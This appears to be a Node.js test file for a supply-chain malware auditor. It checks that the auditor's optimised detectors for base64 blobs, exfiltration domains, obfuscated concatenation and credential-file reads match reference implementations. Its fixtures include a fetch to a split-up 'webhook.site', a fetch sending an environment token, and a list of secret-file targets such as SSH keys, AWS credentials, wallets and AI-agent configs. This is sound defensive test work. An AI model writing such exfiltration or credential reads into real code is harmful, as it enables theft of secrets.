"use strict";

// Contracts behind the engine's module structure and its fast paths. Each fast
// path is checked against the straightforward implementation it replaced, so a
// future edit cannot make them disagree silently.
const test = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs");
const path = require("node:path");
const vm = require("node:vm");

const { createFileScan } = require("../src/audit/file-scan");
const { foldConcats, normalizeForDetection } = require("../src/audit/normalize");
const { hasLongBase64Run } = require("../src/audit/rules/obfuscation");
const { substringFinder, HIGH_CONFIDENCE_EXFIL_DOMAINS } = require("../src/audit/patterns");
const { stripComments } = require("../src/audit/text");
const { BEHAVIOR_RULES } = require("../src/audit/file-audit");
const { createParseCache, parseModule } = require("../src/js-parse");
const { anyTargetMatcher } = require("../src/audit/rules/credentials");
const { SUSPICIOUS_READ_TARGETS, AGENT_CONFIG_READ_TARGETS } = require("../src/credential-targets");
const { isWhitespaceUnit } = require("../src/sensitive-flows");
const { createFlowAnalysis } = require("../src/flow-analysis");
const { createExecutionGraph } = require("../src/execution-graph");

const root = path.join(__dirname, "..");

// Deterministic pseudo-random strings, biased toward the characters each fast
// path cares about so boundary cases are common.
function generator(seed) {
  let state = seed >>> 0;
  const next = () => (state = (Math.imul(state, 1664525) + 1013904223) >>> 0) / 2 ** 32;
  return (alphabet, maxLength) => {
    let out = "";
    const length = Math.floor(next() * maxLength);
    for (let i = 0; i < length; i += 1) out += alphabet[Math.floor(next() * alphabet.length)];
    return out;
  };
}

function corpusTexts() {
  const texts = [];
  for (const cohort of ["benign", "malicious"]) {
    const dir = path.join(root, "benchmark/corpus", cohort);
    for (const name of fs.readdirSync(dir).filter((f) => f.endsWith(".json"))) {
      const files = JSON.parse(fs.readFileSync(path.join(dir, name), "utf8")).evidence?.sourceFiles || {};
      for (const value of Object.values(files)) if (typeof value === "string") texts.push(value);
    }
  }
  return texts;
}

test("hasLongBase64Run agrees exactly with the regex it gates", () => {
  const reference = /(?:^|[^A-Za-z0-9+/])([A-Za-z0-9+/]{240,}={0,2})(?:[^A-Za-z0-9+/]|$)/g;
  const matches = (text) => { reference.lastIndex = 0; return reference.exec(text) !== null; };
  const random = generator(240);
  const samples = [...corpusTexts()];
  for (let i = 0; i < 4000; i += 1) samples.push(random("AAAAAAb9+/-= \né", 700));
  for (const length of [0, 1, 238, 239, 240, 241, 480]) {
    samples.push("A".repeat(length), `-${"A".repeat(length)}-`, `${"A".repeat(length)}===`, `é${"A".repeat(length)}`);
  }
  for (const text of samples) assert.equal(hasLongBase64Run(text), matches(text), JSON.stringify(text.slice(0, 60)));
});

test("foldConcats matches iterated callback folding", () => {
  const ADJACENT = /(['"`])([^'"`\\\r\n]*)\1\s*\+\s*(['"`])([^'"`\\\r\n]*)\3/g;
  const reference = (text) => {
    let out = text;
    for (let pass = 0; pass < 40; pass += 1) {
      ADJACENT.lastIndex = 0;
      const next = out.replace(ADJACENT, (full, q1, s1, q2, s2) => q1 + s1 + s2 + q1);
      if (next === out) break;
      out = next;
    }
    return out;
  };
  const random = generator(7);
  const samples = [...corpusTexts(), "'$1' + '$&'", "\"a\"+'b'+`c`+\"d\"", "'x' +\n 'y'"];
  for (let i = 0; i < 4000; i += 1) samples.push(random("'\"`+ ab$\\\n", 60));
  for (const text of samples) assert.equal(foldConcats(text), reference(text), JSON.stringify(text));
});

test("substringFinder returns the first listed pattern present, like Array.find", () => {
  const find = substringFinder(HIGH_CONFIDENCE_EXFIL_DOMAINS);
  const random = generator(3);
  // Texts are built from domain fragments and whole domains, so most contain
  // none, some contain one, and some contain several in either order.
  const pieces = [...HIGH_CONFIDENCE_EXFIL_DOMAINS, ...HIGH_CONFIDENCE_EXFIL_DOMAINS.map((d) => d.slice(1)), "x", " "];
  const text = () => random(pieces.map((_, i) => String.fromCharCode(65 + i)).join(""), 6)
    .split("").map((ch) => pieces[ch.charCodeAt(0) - 65]).join("");
  for (let i = 0; i < 3000; i += 1) {
    const texts = i % 3 === 0 ? [text()] : [text(), text()];
    const expected = HIGH_CONFIDENCE_EXFIL_DOMAINS.find((p) => texts.some((t) => t.includes(p)));
    assert.equal(find(...texts), expected);
  }
  assert.throws(() => substringFinder(["Upper.case"]), /lowercase without whitespace/);
  assert.throws(() => substringFinder(["has space"]), /lowercase without whitespace/);
});

test("createFileScan views equal their direct definitions and are computed lazily", () => {
  const file = { path: "lib/x.js", content: "// note\nconst u = 'web' + 'hook.site'; fetch(u) /* tail */" };
  const scan = createFileScan(file, { isRuntime: true });
  assert.equal(typeof Object.getOwnPropertyDescriptor(scan, "normalized").get, "function", "not computed before use");
  const { normalized, changed } = normalizeForDetection(file.content);
  assert.equal(scan.normalized, normalized);
  assert.equal(scan.normChanged, changed);
  assert.equal(scan.lower, file.content.toLowerCase());
  assert.equal(scan.code, stripComments(file.content, file.path));
  assert.equal(scan.codeNorm, stripComments(normalized, file.path));
  assert.equal(scan.codeNlower, stripComments(normalized, file.path).toLowerCase());
  assert.equal(scan.exfilDomain, "webhook.site");
  assert.equal(Object.getOwnPropertyDescriptor(scan, "normalized").value, normalized, "cached after first use");
  assert.equal(scan.testCode(/note/), false, "comments are not code");
  assert.equal(scan.testRaw(/note/), true);
});

test("every behavioral rule takes (scan, findings)", () => {
  assert.ok(BEHAVIOR_RULES.length > 10);
  for (const rule of BEHAVIOR_RULES) assert.equal(rule.length, 2, rule.name);
  assert.equal(new Set(BEHAVIOR_RULES).size, BEHAVIOR_RULES.length, "no rule runs twice");
});

test("a shared parse cache parses each source once and leaves analysis unchanged", () => {
  let calls = 0;
  const cached = createParseCache();
  const counting = (source) => { calls += 1; return cached(source); };
  const files = [
    { path: "index.js", content: "const { spawn } = require('child_process'); require('./b'); fetch('https://x.test', { body: process.env.TOKEN })" },
    { path: "b.js", content: "module.exports = 1" },
    { path: "broken.js", content: "function (" }
  ];
  const seeds = new Set(["index.js"]);
  assert.deepEqual(
    JSON.stringify(createExecutionGraph(files, seeds, new Set(), new Set(), { parse: counting })),
    JSON.stringify(createExecutionGraph(files, seeds))
  );
  const shared = createFlowAnalysis(files, { parse: counting });
  for (const file of ["index.js", "b.js", "broken.js"]) {
    assert.deepEqual(JSON.stringify(shared.analyze(file)), JSON.stringify(createFlowAnalysis(files).analyze(file)));
  }
  assert.equal(cached(files[1].content), cached(files[1].content), "same AST object");
  assert.throws(() => cached("function ("), SyntaxError);
  assert.throws(() => cached("function ("), SyntaxError, "failures are remembered and rethrown");
  assert.equal(typeof parseModule, "function");
  assert.ok(calls > 0);
});

test("browser bundle fails loudly on an unbundled module", () => {
  const context = vm.createContext({ window: {}, atob, btoa, TextEncoder, TextDecoder, URL });
  vm.runInContext(fs.readFileSync(path.join(root, "browser-extension/auditor.browser.js"), "utf8"), context);
  assert.equal(typeof context.window.SupplyChainAuditor.auditEvidence, "function");
  assert.throws(
    () => context.window.SupplyChainAuditor.auditEvidence({ packageName: "react", typosquat: true, sourceFiles: {} }),
    /Module not bundled: \.\/typosquat/
  );
});

test("isWhitespaceUnit matches /\\s/ on every UTF-16 code unit", () => {
  for (let unit = 0; unit < 0x10000; unit += 1) {
    assert.equal(isWhitespaceUnit(unit), /\s/.test(String.fromCharCode(unit)), `U+${unit.toString(16)}`);
  }
});

test("credential target gates match exactly when some target does", () => {
  const random = generator(11);
  const fragments = ["'.ssh/id_rsa'", "\"login.keychain-db\"", ".aws/credentials", "'Local State'", "metamask/", "exodus",
    "~/.claude.json", ".cursor/mcp.json", "security find-generic-password", "'.npmrc'", "x", " ", "/", "'"];
  const samples = [...corpusTexts()];
  for (let i = 0; i < 3000; i += 1) samples.push(random(fragments.map((_, k) => String.fromCharCode(65 + k)).join(""), 5)
    .split("").map((ch) => fragments[ch.charCodeAt(0) - 65]).join(random(" ab", 3)));
  for (const targets of [SUSPICIOUS_READ_TARGETS, AGENT_CONFIG_READ_TARGETS]) {
    const mayMatch = anyTargetMatcher(targets);
    for (const text of samples) assert.equal(mayMatch(text), targets.some(({ re }) => re.test(text)), JSON.stringify(text.slice(0, 80)));
  }
  assert.throws(() => anyTargetMatcher([{ re: /a/g }]), /cannot be combined/);
  assert.throws(() => anyTargetMatcher([{ re: /(a)\1/ }]), /cannot be combined/);
});
